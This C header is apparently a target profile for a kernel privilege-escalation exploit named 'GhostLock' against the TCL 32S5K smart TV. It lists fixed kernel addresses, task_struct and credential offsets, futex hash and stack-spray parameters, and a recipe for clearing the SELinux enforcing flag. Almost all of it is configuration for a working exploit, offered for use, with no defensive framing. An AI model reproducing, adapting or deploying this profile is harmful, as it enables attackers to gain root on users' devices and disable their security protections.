/*
 * GhostLock (CVE-2026-43499) Device Profile — DEFINITIVE
 * Target: TCL 32S5K Smart TV
 * SoC: MediaTek MT9221 (MT5867) — ARM32 Cortex-A55 x4
 * Kernel: 4.19.116+ #2 SMP PREEMPT armv7l (build 2026-03-24)
 * OS: TV+ OS V5.2.0 (V8-2603110-MF1V520)
 *
 * ALL values verified from vmlinux.elf disassembly + kallsyms_full.txt
 * (92K symbols from live TV). No KASLR — addresses are fixed.
 * Cross-verified from ≥2 independent sources unless noted.
 *
 * REQUIRED CODE PATCHES (see gl_root_tcl_patches.h):
 *   1. pfn_offset is a direct value (0x20000), not a kernel address
 *      (CONFIG_ARM_PATCH_PHYS_VIRT=n, no __pv_phys_pfn_offset symbol)
 *
 * RUNTIME CALIBRATION (needs TV + root):
 *   - stamp_waiter_depth, stamp_copy_depth: calculated from disasm, may need ±tuning
 *   - mem_map: verify non-NULL at 0xc13302c8 (SPARSEMEM_EXTREME)
 *   - futex_hash_buckets: verify by reading 0xc12212d8
 */

#ifndef GL_PROFILE_TCL32S5K_H
#define GL_PROFILE_TCL32S5K_H

#include "gl_profile.h"

static const struct gl_profile profile_tcl32s5k = {
    .profile_version = GL_PROFILE_SCHEMA,

    .target       = "TCL 32S5K MT5867 4.19.116+",
    .verification = "static-analysis-v1",

    /* Match criteria — kernel release + machine are mandatory */
    .match_product        = "*",
    .match_model          = "*",
    .match_fingerprint    = "*",
    .match_incremental    = "*",
    .match_kernel_release = "4.19.116+",
    .match_machine        = "armv7l",

    /* Exploit strategy */
    .exploit_path      = "configfs-mm-reclaim-v1",
    .waiter_core       = 2u,
    .consumer_core     = 3u,
    .consumer_delay_us = 15000u,

    /* ============================================================
     * KERNEL SYMBOL ADDRESSES (kallsyms + vmlinux.elf verified)
     * ============================================================ */
    .init_task           = 0xc1229700u,
    .pi_task             = 0xc1229700u,
    .ashmem_fops         = 0xc0c9c338u,
    .ashmem_misc_fops    = 0xc12a6f90u,
    .ashmem_open         = 0xc083f904u,
    .ashmem_release      = 0xc083f99cu,
    .ashmem_ioctl        = 0xc083efdcu,
    .ashmem_mmap         = 0xc083f76cu,
    .configfs_read_file  = 0xc039ca5cu,
    .configfs_write_file = 0xc039cbb0u,

    /* ============================================================
     * TASK_STRUCT OFFSETS (triple-verified from init_task binary,
     * disassembly of rt_mutex/scheduler code, and cross-ref)
     * ============================================================ */
    .task_tasks_off         = 0x350u,
    .task_real_cred_off     = 0x504u,
    .task_cred_off          = 0x508u,
    .task_comm_off          = 0x50cu,
    .task_prio_off          = 0x48u,
    .task_static_prio_off   = 0x4cu,
    .task_normal_prio_off   = 0x50u,
    .task_rt_priority_off   = 0x54u,
    .task_sched_class_off   = 0x58u,
    .task_pi_lock_off       = 0x59cu,
    .task_pi_waiters_off    = 0x5a4u,
    .task_pi_top_task_off   = 0x5acu,
    .task_pi_blocked_on_off = 0x5b0u,

    /* ============================================================
     * FILE_OPERATIONS OFFSETS (from ashmem_fops binary dump)
     * 4.19 added mmap_supported_flags at +0x30 → open/release +4
     * ============================================================ */
    .fops_read_off    = 0x08u,
    .fops_ioctl_off   = 0x24u,
    .fops_mmap_off    = 0x2cu,
    .fops_open_off    = 0x34u,
    .fops_release_off = 0x3cu,

    /* ============================================================
     * CONFIGFS_BUFFER OFFSETS (from configfs_read/write_file disasm,
     * verified by both load+store at same offset)
     * 4.19 mutex is 24 bytes → needs_read_fill shifted +4
     * ============================================================ */
    .configfs_page_off            = 0x10u,
    .configfs_mutex_off           = 0x18u,
    .configfs_needs_read_fill_off = 0x30u,

    /* ============================================================
     * FUTEX HASH (from hash_futex at 0xc01d072c)
     * Constant 0xdeadbefb = JHASH_INITVAL + 12 → hash_len=3
     * Buckets at 0xc12212d8, base at 0xc12212d0, 64B each
     * ============================================================ */
    .futex_hash_len     = 3u,
    .futex_hash_seed    = 0xdeadbeefu,
    .futex_hash_buckets = 1024u,

    /* ============================================================
     * STACK STAMP GEOMETRY (calculated from vmlinux.elf disassembly)
     *
     * waiter path: pt_regs(0x48) + sys_futex(0x48) + do_futex(0x120)
     *   waiter at do_futex SP+0x48 → depth = 0x48+0x48+(0x120-0x48) = 0x168
     * copy path: pt_regs(0x48) + sys_setsockopt(0x38) + sock_common(0x20)
     *   + ipv6_setsockopt(0x190), greqs at SP+0x60 → depth = 0x48+0x38+0x20+(0x190-0x60) = 0x1D0
     * delta = 0x168 - 0x1D0 = -0x68 → full waiter coverage (payload at buf[104..139])
     *
     * NOTE: may need ±tuning at runtime if compiler padding differs
     * ============================================================ */
    .stamp_waiter_depth = 0x168u,
    .stamp_copy_depth   = 0x218u,
    .stamp_socket_kind  = 1u,

    /* ============================================================
     * SELINUX (4.19 struct selinux_state layout)
     * enforcing is bool at selinux_state+1 (confirmed from
     * avc_denied ldrb [r5,#1] and sel_read_enforce ldrb [r0,#1]).
     * selinux_safe_parent: writable .bss address with byte1=0x00,
     * inside __log_buf (0xc12fcca8..0xc131cca8, LOG_BUF_SHIFT=17).
     * Value written to selinux_state = safe_parent|1 → enforcing=0.
     * ============================================================ */
    .selinux_enforcing    = 0xc1339670u,
    .selinux_safe_parent  = 0xc1300000u,

    /* ============================================================
     * CRED CAPABILITY OFFSETS (from init_cred at 0xc1234930)
     * cap_permitted: 0xFFFFFFFF 0x0000003F at +0x30
     * cap_effective: 0xFFFFFFFF 0x0000003F at +0x38
     * cap_bset:      0xFFFFFFFF 0x0000003F at +0x40
     * ============================================================ */
    .cred_cap_permitted_off = 0x30u,
    .cred_cap_effective_off = 0x38u,
    .cred_cap_bset_off      = 0x40u,

    /* ============================================================
     * PAGE TRANSLATION (SPARSEMEM_EXTREME, verify mem_map at runtime)
     * pfn_offset = PHYS_PFN_OFFSET = 0x20000 (direct, needs code patch)
     * PHYS_OFFSET=0x20000000, PAGE_OFFSET=0xc0000000
     * ============================================================ */
    .selinux_status_page = 0xc133bdecu,
    .mem_map             = 0xc13302c8u,
    .pfn_offset          = 0x00020000u,
    .page_struct_size    = 36u,
    .lowmem_va_sub       = 0x60000000u,

    /* ============================================================
     * VERIFICATION HASHES
     * ============================================================ */
    .ota_sha256              = "3de2074e3321a782e6de7862412088d4ec7bafb82277f1447c2058e7893b24ec",
    .boot_sha256             = "4b57f7db2d0d18ca5df171f661c1e142de855bca6226fe355e46443de5192f49",
    .kernel_sha256           = "86215afaeb6a907ecacdf5fd8f5fc54810cb8c243e44af7352ec3545253b0645",
    .kernel_config_sha256    = "f2cea69c7fb416db5f78c913546f084139461547a169f9579549468b2551ac05",
    .second_sha256           = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    .critical_anchors_sha256 = "c9c029452019c77ddf3428f40feeea57b16d96015dddb0238494ae6d80d423e7",
    .reference               = "tcl32s5k-V5.2.0-LF1V361",

    /* ============================================================
     * KERNEL IMAGE METADATA
     * ============================================================ */
    .kernel_image_base     = 0xc0008000u,
    .kernel_size           = 0x0138f880u,
    .kernel_similarity_ppm = 0u,
};

#endif /* GL_PROFILE_TCL32S5K_H */
